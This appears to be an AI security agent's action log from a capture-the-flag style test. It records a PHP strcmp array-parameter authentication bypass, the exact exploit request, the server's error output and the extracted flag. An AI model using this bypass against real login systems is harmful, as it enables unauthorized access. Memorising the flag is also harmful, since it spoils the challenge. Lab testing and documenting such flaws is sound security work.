# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: strcmp数组绕过命中，flag已提取，记录证据并上报

## Params

```json
{"@action":"output_evidence","evidence":"## 新增待测试列表\n\n无（当前子任务已完成命中）\n\n## strcmp数组绕过确认命中\n\n**主体**: `GET /index.php?username=admin\u0026password[]=wrong`\n**动作**: PHP 5.6 strcmp() 函数传入数组参数返回 NULL，NULL==0 为 true，绕过认证\n**观测**: HTTP 200, Content-Length 3386, 响应体包含 `strcmp() expects parameter 1 to be string, array given in /var/www/html/index.php on line 71` 及 `flag{5a33e31a-7627-4044-964f-744917d6ca5f}`\n**控制含义**: 认证逻辑使用 strcmp($_GET['password'], $real_password)==0 进行密码校验，PHP 5.6 下数组输入触发类型错误返回 NULL，弱比较 NULL==0 为 true 导致绕过","human_readable_thought":"strcmp数组绕过命中，flag已提取，记录证据并上报","identifier":"strcmp_array_bypass_flag","next_movements":[{"content":"strcmp数组绕过命中，flag{5a33e31a-7627-4044-964f-744917d6ca5f} 已提取","id":"strcmp_array_bypass","op":"done"},{"content":"上报 strcmp 数组绕过漏洞到风险库","id":"report_strcmp_risk","op":"add"}],"server_name":""}
```

